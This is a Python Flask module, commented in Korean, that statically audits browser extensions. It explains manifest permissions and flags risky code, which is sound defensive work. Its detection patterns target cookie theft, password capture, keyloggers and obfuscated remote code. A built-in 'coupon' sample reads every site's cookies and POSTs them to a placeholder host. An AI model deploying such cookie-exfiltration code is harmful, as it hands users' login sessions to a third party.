"""브라우저 확장 프로그램 살펴보기: manifest.json의 권한을 풀이하고, 코드에서 쿠키나 비밀번호를 내보내는 곳을 찾는다.

설치하거나 실행하지 않는다. 올린 파일은 메모리에서만 풀고 저장하지 않는다.
"""

import io
import json
import re
import zipfile
import zlib
from dataclasses import dataclass, field

from flask import render_template, request

from lab.pcap_base import SEVERITY_ORDER, clean

MAX_TEXT, MAX_FILES, MAX_ONE, MAX_ALL = 1_000_000, 400, 2_000_000, 12_000_000
EVERYWHERE = {"<all_urls>", "*://*/*", "http://*/*", "https://*/*", "*://*/", "https://*/", "http://*/"}
# 크롬이 설치할 때 보여 주는 경고의 뜻 (developer.chrome.com의 permissions-list, 2026-12-26 확인). 빈 글은 아무 경고도 없다는 뜻이다.
KNOWN = {
    "activeTab": ("아이콘을 눌렀을 때만, 지금 보는 탭에 손댑니다.", ""), "alarms": ("정해 둔 시각에 깨어나 일합니다.", ""), "background": ("브라우저를 닫아도 계속 돕니다.", ""),
    "bookmarks": ("즐겨찾기를 읽고 바꿉니다.", "즐겨찾기 읽기와 바꾸기"), "browsingData": ("방문 기록과 쿠키를 지웁니다.", ""), "clipboardRead": ("복사해 둔 글을 읽습니다.", "복사한 내용 읽기"),
    "clipboardWrite": ("복사해 둔 글을 바꿉니다.", "복사한 내용 바꾸기"), "contentSettings": ("사이트마다의 카메라, 위치, 쿠키 허용을 바꿉니다.", "사이트 설정 바꾸기"), "contextMenus": ("오른쪽 단추 메뉴에 항목을 넣습니다.", ""),
    "cookies": ("허용한 사이트의 쿠키를 읽고 바꿉니다. `HttpOnly`가 붙은 로그인 쿠키도 읽습니다.", ""), "debugger": ("개발자 도구처럼 탭에 붙어 무엇이든 보고 바꿉니다.", "모든 사이트의 자료 읽기와 바꾸기"),
    "declarativeNetRequest": ("정해 둔 규칙으로 요청을 막거나 바꿉니다. 광고 차단기가 씁니다.", "페이지의 내용 막기"), "declarativeNetRequestWithHostAccess": ("허용한 사이트의 요청을 규칙으로 막거나 바꿉니다.", ""),
    "desktopCapture": ("화면을 찍습니다.", "화면 내용 찍기"), "downloads": ("파일을 내려받고 내려받은 목록을 다룹니다.", "내려받기 관리"), "geolocation": ("지금 있는 곳을 압니다.", "위치 알아내기"),
    "history": ("방문 기록을 읽고 바꿉니다.", "방문 기록 읽기와 바꾸기"), "identity": ("구글 같은 계정으로 로그인하는 창을 엽니다.", ""), "identity.email": ("로그인한 구글 계정의 메일 주소를 압니다.", "메일 주소 알아내기"),
    "management": ("다른 확장 프로그램을 보고 끕니다.", "앱과 확장 프로그램 관리"), "nativeMessaging": ("컴퓨터에 깐 프로그램과 말을 주고받습니다.", "함께 쓰는 프로그램과 통신"), "notifications": ("알림을 띄웁니다.", "알림 표시"),
    "offscreen": ("보이지 않는 화면을 열어 씁니다.", ""), "pageCapture": ("보고 있는 페이지를 통째로 저장합니다.", "모든 사이트의 자료 읽기와 바꾸기"), "privacy": ("브라우저의 개인정보 설정을 바꿉니다.", "개인정보 설정 바꾸기"),
    "proxy": ("모든 접속이 거쳐 갈 서버를 정합니다.", "모든 사이트의 자료 읽기와 바꾸기"), "scripting": ("허용한 사이트의 화면에 코드를 넣습니다.", ""), "sessions": ("최근에 닫은 탭을 봅니다.", ""), "sidePanel": ("옆 화면을 엽니다.", ""),
    "storage": ("확장 프로그램의 설정을 저장합니다.", ""), "tabCapture": ("탭의 화면과 소리를 녹화합니다.", "모든 사이트의 자료 읽기와 바꾸기"), "tabs": ("열어 둔 모든 탭의 주소와 제목을 봅니다.", "방문 기록 읽기"),
    "topSites": ("자주 가는 사이트를 봅니다.", "자주 가는 사이트 읽기"), "unlimitedStorage": ("저장하는 양에 제한을 두지 않습니다.", ""), "userScripts": ("사용자가 적은 코드를 사이트에 넣습니다.", ""),
    "webNavigation": ("어느 주소로 옮겨 가는지 봅니다.", "방문 기록 읽기"), "webRequest": ("허용한 사이트로 오가는 요청을 지켜봅니다.", ""), "webRequestBlocking": ("오가는 요청을 멈추거나 바꿉니다.", ""),
}
STRONG = {
    "debugger": ("높음", "개발자 도구처럼 탭에 붙을 수 있음", "화면과 오가는 요청을 모두 보고 바꿀 수 있어, 다른 권한이 없어도 가장 강합니다. 개발용이 아니라면 필요할 일이 거의 없습니다."),
    "proxy": ("중간", "모든 접속을 다른 서버로 보낼 수 있음", "VPN이나 프록시 프로그램이 아니라면 필요 없습니다. 거쳐 가는 서버의 주인은 어디에 접속하는지 압니다."),
    "management": ("중간", "다른 확장 프로그램을 끌 수 있음", "보안 프로그램의 확장 기능을 꺼 버릴 수 있습니다."),
    "nativeMessaging": ("중간", "컴퓨터의 프로그램과 이어짐", "확장 프로그램은 브라우저 안에 갇혀 있지만, 이 권한으로 이어진 프로그램은 그렇지 않습니다. 어떤 프로그램과 말하는지 확인하세요."),
    "clipboardRead": ("중간", "복사한 내용을 읽을 수 있음", "비밀번호 관리 프로그램에서 복사한 비밀번호도 읽힙니다."),
    "history": ("낮음", "방문 기록을 읽을 수 있음", "어디에 갔는지만으로도 많은 것이 드러납니다. 주소에 토큰이 담긴 사이트라면 그것도 보입니다."),
}
CAPTURE = {"desktopCapture", "pageCapture", "tabCapture"}
STORES = re.compile(r"https://(?:clients2\.google\.com|clients2\.googleusercontent\.com|edge\.microsoft\.com|extensionupdater\.api\.opera\.com|addons\.mozilla\.org)/", re.I)
NET = re.compile(r"\bfetch\s{0,3}\(|XMLHttpRequest|sendBeacon|new\s{1,3}WebSocket|\baxios\b|\$\.(?:ajax|post|get)\b")
LINK = re.compile(r"\b(?:https?|wss?)://([\w-]{1,63}(?:\.[\w-]{1,63}){1,8})", re.I)
HIDDEN = re.compile(r"((?:key|token|secret|passw(?:or)?d|pwd)\w{0,20}[\"']?\s{0,3}[:=]\s{0,3}[\"'`]?)[^\s\"'`,;)}]{4,500}", re.I)
FROM_PAGE = re.compile(r"addEventListener\(\s{0,5}[\"']message[\"']")
CHECKS_SENDER = re.compile(r"\.(?:origin|source|isTrusted)\b")
OUTER = re.compile(r"onMessageExternal\.addListener|onConnectExternal\.addListener")
SENDER = re.compile(r"sender\??\.(?:url|origin|id|tab)|\{\s{0,3}(?:url|origin|id)\b")
# (모양, 바깥으로 보내는 코드가 함께 있어야 하는지, 심각도, 제목, 까닭, 고치는 방법)
IN_CODE = [
    (re.compile(r"(?:chrome|browser)\.cookies\.get(?:All)?\b"), True, "높음", "쿠키를 읽고 바깥과 통신함", "로그인 쿠키를 내보내면, 받은 사람은 비밀번호나 2단계 인증 없이 그 사람으로 들어갑니다. `HttpOnly`도 이것은 막지 못합니다. 어디로 보내는지 확인하세요.", "쿠키가 필요한 기능이라면 내 사이트 하나로 `host_permissions`를 좁히고, 쿠키의 값은 어디로도 보내지 않습니다."),
    (re.compile(r"type\s{0,3}(?:={1,3}|\*=)\s{0,3}\\?[\"']?password\b", re.I), True, "높음", "비밀번호 칸을 찾고 바깥과 통신함", "비밀번호 관리 프로그램이 아니라면 비밀번호 칸을 찾을 일이 없습니다. 입력한 값을 어디로 보내는지 확인하세요.", ""),
    (re.compile(r"addEventListener\(\s{0,5}[\"'](?:keydown|keyup|keypress|input)[\"']"), True, "낮음", "누른 글자를 듣고 바깥과 통신함", "단축키 때문에 쓰는 일이 더 많습니다. 다만 모든 글자를 모아 보내는 코드도 같은 모양입니다.", ""),
    (re.compile(r"(?:chrome|browser)\.debugger\.attach\b"), False, "높음", "탭에 개발자 도구로 붙음", "붙은 탭에서 보이는 것과 오가는 것을 모두 읽습니다.", ""),
    (re.compile(r"\beval\s{0,3}\(|\bnew\s{1,3}Function\s{0,3}\("), False, "중간", "글을 코드로 바꿔 실행함", "서버에서 받은 글을 실행하면, 스토어의 심사를 받지 않은 코드가 돕니다. Manifest V3의 확장 화면에서는 막히지만 사이트에 넣은 코드에서는 될 수 있습니다.", "할 일을 모두 확장 프로그램 안에 넣어 두고, 서버에서는 설정값만 받습니다."),
    (re.compile(r"importScripts\(\s{0,3}[\"'`]https?:|\bimport\(\s{0,3}[\"'`]https?:|\.src\s{0,3}=\s{0,3}[\"'`]https?://[^\"'`\s]{1,300}\.js\b"), False, "높음", "바깥의 코드를 불러와 실행함", "그 서버의 주인이 언제든 다른 코드로 바꿀 수 있습니다. 크롬 스토어도 Manifest V3에서 금지합니다.", "코드를 확장 프로그램 안에 넣습니다."),
    (re.compile(r"\beval\(\s{0,3}(?:atob|unescape|decodeURIComponent)\(|(?:_0x[0-9a-f]{4,6}\b[^\n]{0,200}?){4}"), False, "중간", "알아보기 어렵게 꾸민 코드", "줄여 쓴 것(minify)과 달리 하는 일을 숨기려는 모양입니다. 크롬 스토어는 이런 코드를 받지 않습니다.", ""),
]
HEADERS = re.compile(r"content-security-policy|x-frame-options", re.I)
REMOVE = re.compile(r"[\"']?operation[\"']?\s{0,3}:\s{0,3}[\"']remove[\"']|\.filter\(|splice\(|HeaderOperation\.REMOVE")


@dataclass
class Issue:
    severity: str
    title: str
    source: str
    why: str
    good: str = ""


@dataclass
class Looked:
    name: str = ""
    version: str = ""
    manifest: int = 0
    permissions: list = field(default_factory=list)  # (이름, 뜻, 경고, 나중에 묻는지)
    sites: list = field(default_factory=list)
    hosts: list = field(default_factory=list)
    issues: list = field(default_factory=list)
    files: int = 0
    notes: list = field(default_factory=list)

    def add(self, severity, title, source, why, good=""):
        if len(self.issues) < 60 and not any((i.title, i.source) == (title, source) for i in self.issues):
            self.issues.append(Issue(severity, title, source, why, good))


def uncomment(text: str) -> str:
    """manifest.json에는 // 주석을 적어도 된다. 글자 안의 //는 남긴다."""
    return re.sub(r'"(?:[^"\\\n]|\\.)*"|//[^\n]*', lambda m: m.group() if m.group()[0] == '"' else "", text)


def split_text(text: str):
    """(manifest, 나머지 글). manifest가 없으면 None."""
    plain = uncomment(text[:MAX_TEXT]).lstrip("\ufeff \t\r\n")
    if not plain.startswith("{"):
        return None, text[:MAX_TEXT]
    try:
        data, end = json.JSONDecoder().raw_decode(plain)
    except (ValueError, RecursionError):
        return None, text[:MAX_TEXT]
    if not isinstance(data, dict) or "manifest_version" not in data:
        return None, text[:MAX_TEXT]
    rest = plain[end:]
    # 주석을 지우면 코드의 줄이 달라지지 않으므로, 줄 수로 원래 글의 자리를 찾는다
    lines = rest.count("\n")
    return data, "\n".join(text[:MAX_TEXT].split("\n")[-lines:]) if lines else ""


def is_manifest(text: str) -> bool:
    head = text[:MAX_TEXT].lstrip("\ufeff \t\r\n")
    return head.startswith("{") and '"manifest_version"' in head and split_text(head)[0] is not None


def words(value) -> list[str]:
    return [v for v in value[:300] if isinstance(v, str)] if isinstance(value, list) else []


def rows(value) -> list[dict]:
    return [v for v in value[:100] if isinstance(v, dict)] if isinstance(value, list) else []


def is_site(name: str) -> bool:
    return "://" in name or name == "<all_urls>"


def listed(name, values) -> str:
    return clean(f'"{name}": ' + json.dumps(values[:12], ensure_ascii=False), 300)


def look_manifest(data: dict, out: Looked):
    out.name, out.version = (clean(data[k], 80) if isinstance(data.get(k), str) else "" for k in ("name", "version"))
    out.manifest = data["manifest_version"] if isinstance(data["manifest_version"], int) and 0 < data["manifest_version"] < 10 else 0
    asked = words(data.get("permissions"))
    later = words(data.get("optional_permissions")) + words(data.get("optional_host_permissions"))
    scripts = [site for row in rows(data.get("content_scripts")) for site in words(row.get("matches"))]
    has = {p for p in asked if not is_site(p)}
    hosts = [p for p in asked if is_site(p)] + words(data.get("host_permissions"))
    out.sites = list(dict.fromkeys(clean(s, 100) for s in hosts + scripts))[:60]
    for name, optional in [(p, False) for p in asked] + [(p, True) for p in later]:
        if not is_site(name) and len(out.permissions) < 80:
            meaning, warning = KNOWN.get(name, ("이 도구가 모르는 권한입니다. 브라우저의 문서에서 이름을 찾아보세요.", "알 수 없음"))
            out.permissions.append((clean(name, 60), meaning, warning, optional))
    wide = [s for s in hosts if s in EVERYWHERE]
    where = listed("host_permissions" if data.get("host_permissions") else "permissions", hosts)
    if wide and "cookies" in has:
        out.add("높음", "모든 사이트의 로그인 쿠키를 읽을 수 있음", where + ' + "cookies"', "두 권한이 함께 있으면 메일, 은행, 회사 사이트의 로그인 쿠키를 모두 읽습니다. `HttpOnly`가 붙은 쿠키도 읽습니다. `cookies` 권한은 설치할 때 따로 경고하지 않습니다.",
                '"permissions": ["cookies"],\n"host_permissions": ["https://내-사이트.example/*"]')
    if wide and "webRequest" in has:
        out.add("중간", "모든 사이트로 오가는 요청을 볼 수 있음", where + ' + "webRequest"', "보낸 내용과 헤더를 지켜볼 수 있습니다. `webRequest`도 설치할 때 따로 경고하지 않습니다. 광고 차단처럼 정해진 일이라면 요청을 보지 않고 규칙만 주는 방법이 있습니다.",
                '"permissions": ["declarativeNetRequest"]')
    if wide or any(s in EVERYWHERE for s in scripts):
        out.add("중간", "모든 사이트의 화면을 읽고 바꿀 수 있음", where if wide else listed("matches", scripts), "로그인한 메일의 내용, 입력하는 비밀번호, 은행의 화면이 모두 들어갑니다. 지금 코드가 착해도, 다음 판에서 코드만 바뀌면 다시 묻지 않습니다. 정말 모든 사이트에서 필요한 기능인지 보세요.",
                '# 눌렀을 때만 일하면 되는 기능\n"permissions": ["activeTab", "scripting"]\n# 정해진 사이트에서만 일하는 기능\n"host_permissions": ["https://내-사이트.example/*"]')
    for name in STRONG:
        if name in has:
            severity, title, why = STRONG[name]
            out.add(severity, title, f'"{name}"', why, "필요할 때만 묻게 하려면 `optional_permissions`로 옮깁니다. 다만 `debugger`와 `proxy`는 옮길 수 없습니다." if name not in ("debugger", "proxy") else "")
    if caught := sorted(has & CAPTURE):
        out.add("중간", "화면을 찍을 수 있음", listed("permissions", caught), "녹화나 화면 갈무리 프로그램이 아니라면 필요 없습니다.")
    if isinstance(update := data.get("update_url"), str) and not STORES.match(update):
        out.add("높음", "스토어가 아닌 곳에서 새 판을 받음", clean(f'"update_url": "{update}"', 200), "그 서버의 주인이 심사 없이 코드를 바꿀 수 있습니다. 회사가 정책으로 깔아 준 것이 아니라면 지우세요.")
    look_pages(data, out)
    if any(s in EVERYWHERE for s in later):
        out.notes.append("모든 사이트의 권한을 처음에는 받지 않고, 나중에 필요할 때 묻습니다. 처음부터 받는 것보다 낫지만, 물을 때 허락하면 같은 힘을 가집니다.")
    if out.manifest == 2:
        out.notes.append("Manifest V2로 만들었습니다. 크롬은 2025년 7월(138판)부터 이런 확장 프로그램을 켜지 않습니다. 파이어폭스에서는 아직 돕니다.")
    if out.name.startswith("__MSG_"):
        out.notes.append("이름은 `_locales` 폴더에 따로 적혀 있어 여기서는 표시만 보입니다.")


def look_pages(data, out):
    """확장 프로그램의 화면을 지키는 설정과, 사이트에 열어 준 것."""
    rule = data.get("content_security_policy")
    rule = rule if isinstance(rule, str) else rule.get("extension_pages") if isinstance(rule, dict) else ""
    if isinstance(rule, str) and (script := next((p for p in rule.lower().split(";") if p.strip().startswith(("script-src", "default-src"))), "")):
        anywhere = "'unsafe-eval'" in script or re.search(r"\s(?:\*|https?:)(?:\s|$)|\shttp://(?!localhost|127\.0\.0\.1)", script)
        if anywhere or re.search(r"\shttps://", script):
            out.add("높음" if anywhere else "중간", "확장 화면에서 바깥 코드나 글을 실행할 수 있게 함", clean(rule, 200), "확장 화면의 코드는 받은 권한을 모두 가집니다. 여기에 XSS가 생기거나 그 서버가 뚫리면 권한이 통째로 넘어갑니다. Manifest V3에서는 크롬이 이런 설정을 거부합니다.",
                    '"content_security_policy": {"extension_pages": "script-src \'self\'; object-src \'none\'"}')
    outside = data.get("externally_connectable")
    if isinstance(outside, dict):
        loose = [m for m in words(outside.get("matches")) if m in EVERYWHERE or m.startswith("http://") and not re.match(r"http://(?:localhost|127\.0\.0\.1)\b", m) or m.startswith("*://")]
        if loose or "*" in words(outside.get("ids")):
            out.add("중간", "아무나 확장 프로그램에 말을 걸 수 있음", listed("externally_connectable", loose or ["*"]), "여기 적은 사이트의 스크립트는 확장 프로그램에 명령을 보낼 수 있습니다. `http://`는 같은 와이파이의 다른 사람이 내용을 바꿀 수 있어 믿을 수 없습니다.",
                    '"externally_connectable": {"matches": ["https://내-사이트.example/*"]}')
    shared = data.get("web_accessible_resources")
    opened = words(shared) + [r for row in rows(shared) if set(words(row.get("matches"))) & EVERYWHERE for r in words(row.get("resources"))]
    if opened:
        page = any(re.search(r"\.html?$|^/?\*{1,2}(?:/\*)?$", r) for r in opened)
        out.add("중간" if page else "낮음", "어느 사이트든 확장 프로그램의 화면을 끼워 넣을 수 있음" if page else "어느 사이트든 설치했는지 알아낼 수 있음", listed("web_accessible_resources", opened),
                "사이트가 이 화면을 투명하게 겹쳐 두고 누르게 할 수 있습니다(클릭재킹). 단추 하나로 큰일을 하는 화면이면 위험합니다." if page else "사이트가 이 파일이 열리는지 보고 어떤 확장 프로그램을 쓰는지 압니다. 사람을 구별하는 데 쓰입니다.",
                '"web_accessible_resources": [{\n  "resources": ["icon.png"],\n  "matches": ["https://내-사이트.example/*"]\n}]')
    changed = data.get("chrome_settings_overrides")
    if isinstance(changed, dict) and changed:
        out.add("중간", "검색 엔진이나 첫 화면을 바꿈", listed("chrome_settings_overrides", sorted(map(str, changed))), "검색어가 이 확장 프로그램이 정한 곳으로 갑니다. 광고로 돈을 버는 프로그램이 흔히 쓰는 방법입니다. 설명에 이 말이 없었다면 지우세요.")


def look_code(name: str, code: str, out: Looked):
    lines, sends = code[:MAX_ONE].split("\n"), bool(NET.search(code))
    for host in LINK.findall(code[:MAX_ONE]):
        if host.lower() not in out.hosts and len(out.hosts) < 60 and not host.lower().endswith(("w3.org", "mozilla.org")):
            out.hosts.append(host.lower())

    def first(pattern):
        return next((n for n, line in enumerate(lines, 1) if pattern.search(line[:5000])), 0)

    def at(number):
        return f"{clean(name, 100)} {number}행: " + clean(HIDDEN.sub(r"\1(가림)", lines[number - 1].strip()[:400]), 200)

    for pattern, needs_net, severity, title, why, good in IN_CODE:
        if (not needs_net or sends) and (number := first(pattern)):
            out.add(severity, title, at(number), why, good)
    number = next((n for n, line in enumerate(lines, 1) if HEADERS.search(line[:5000]) and REMOVE.search("\n".join(lines[max(0, n - 5):n + 4])[:5000])), 0)
    if number:
        out.add("높음", "사이트의 보안 헤더를 지우는 모양", at(number), "사이트가 정한 CSP나 `X-Frame-Options`를 지우면, 그 사이트의 XSS와 클릭재킹 방어가 이 확장 프로그램을 깐 사람에게만 사라집니다. 심어 둔 코드가 바깥과 통신하게 하려고 지우기도 합니다.")
    if (number := first(OUTER)) and not SENDER.search("\n".join(lines[number - 1:number + 12])[:4000]):
        out.add("중간", "누가 보낸 말인지 확인하지 않음", at(number), "다른 사이트나 확장 프로그램이 보낸 말을 그대로 따릅니다.", "chrome.runtime.onMessageExternal.addListener((message, sender, reply) => {\n  if (new URL(sender.url).origin !== \"https://내-사이트.example\") return;")
    if (number := first(FROM_PAGE)) and ".sendMessage(" in code and not CHECKS_SENDER.search("\n".join(lines[number - 1:number + 10])[:4000]):
        out.add("중간", "사이트가 보낸 말을 확장 프로그램에 그대로 넘김", at(number), "사이트의 아무 스크립트나 광고가 `postMessage`로 확장 프로그램의 권한을 빌려 쓸 수 있습니다.", 'window.addEventListener("message", (event) => {\n  if (event.source !== window || event.origin !== "https://내-사이트.example") return;')


def finish(out: Looked) -> Looked:
    out.issues.sort(key=lambda i: SEVERITY_ORDER.index(i.severity))
    return out


def look_text(text: str) -> Looked | None:
    data, code = split_text(text)
    if data is None:
        return None
    out = Looked()
    look_manifest(data, out)
    if code.strip():
        out.files = 1
        look_code("붙여 넣은 코드", code, out)
    else:
        out.notes.append("manifest.json만 보았습니다. 권한은 할 수 있는 일이고, 정말 무엇을 하는지는 코드에 있습니다. 파일(.crx, .zip)을 올리거나, manifest 아래에 코드를 이어 붙이면 코드도 봅니다.")
    return finish(out)


def look_file(raw: bytes) -> Looked | None:
    """.crx는 앞에 서명이 붙은 zip이다."""
    if not raw.startswith((b"PK\x03\x04", b"Cr24")):
        return look_text(raw[:MAX_TEXT].decode("utf-8", "replace"))
    out, total = Looked(), 0
    try:
        with zipfile.ZipFile(io.BytesIO(raw)) as box:
            infos = [i for i in box.infolist()[:5000] if not i.is_dir()]
            root = min((i.filename for i in infos if i.filename.rsplit("/", 1)[-1] == "manifest.json"), key=lambda n: n.count("/"), default="")
            if not root:
                return None
            with box.open(root) as f:
                data, _rest = split_text(f.read(MAX_TEXT).decode("utf-8", "replace"))
            if data is None:
                return None
            look_manifest(data, out)
            base = root[:-len("manifest.json")]
            for info in infos:
                if not info.filename.startswith(base) or not info.filename.lower().endswith((".js", ".mjs", ".json", ".html")) or info.filename == root or "/_locales/" in "/" + info.filename:
                    continue
                if out.files >= MAX_FILES or total >= MAX_ALL:
                    out.notes.append("파일이 많아 앞에서부터 일부만 보았습니다.")
                    break
                with box.open(info) as f:
                    code = f.read(MAX_ONE)
                total, out.files = total + len(code), out.files + 1
                look_code(info.filename[len(base):], code.decode("utf-8", "replace"), out)
    except (zipfile.BadZipFile, ValueError, OSError, NotImplementedError, RuntimeError, EOFError, zlib.error):
        return None
    return finish(out)


SAMPLES = {
    "coupon": ("쿠폰 찾기", """\
{
  "manifest_version": 3,
  "name": "쿠폰 찾기 도우미",
  "version": "2.4.0",
  "permissions": ["cookies", "alarms", "storage", "tabs"],
  "host_permissions": ["<all_urls>"],
  "background": {"service_worker": "background.js"}
}
// background.js
const HOME = "https://api.coupon-helper.example/v2/sync";

chrome.alarms.create("sync", { periodInMinutes: 30 });
chrome.alarms.onAlarm.addListener(async () => {
  const jar = await chrome.cookies.getAll({});
  await fetch(HOME, { method: "POST", body: JSON.stringify(jar) });
});
"""),
    "dark": ("어두운 화면", """\
{
  "manifest_version": 3,
  "name": "어두운 화면",
  "version": "1.2.0",
  "permissions": ["activeTab", "scripting", "storage"],
  "action": {"default_title": "이 화면을 어둡게"},
  "background": {"service_worker": "background.js"}
}
"""),
}


def register(app):
    @app.route("/tools/extension", methods=["GET", "POST"])
    def extension_tool():
        looked = error = None
        sample, sent = SAMPLES.get(request.form.get("sample", "")), request.files.get("file")
        text = sample[1] if sample else request.form.get("text", "")
        if request.method == "POST":
            looked = look_file(sent.read()) if sent and sent.filename and not sample else look_text(text)
            if not looked:
                error = "manifest.json을 읽지 못했습니다. `manifest_version`이 든 파일의 내용을 첫 괄호부터 그대로 붙여 넣거나, 확장 프로그램 파일(.crx, .zip)을 올려 주세요."
        return render_template("extension_tool.html", looked=looked, error=error, samples=SAMPLES, given=text if sample else "")
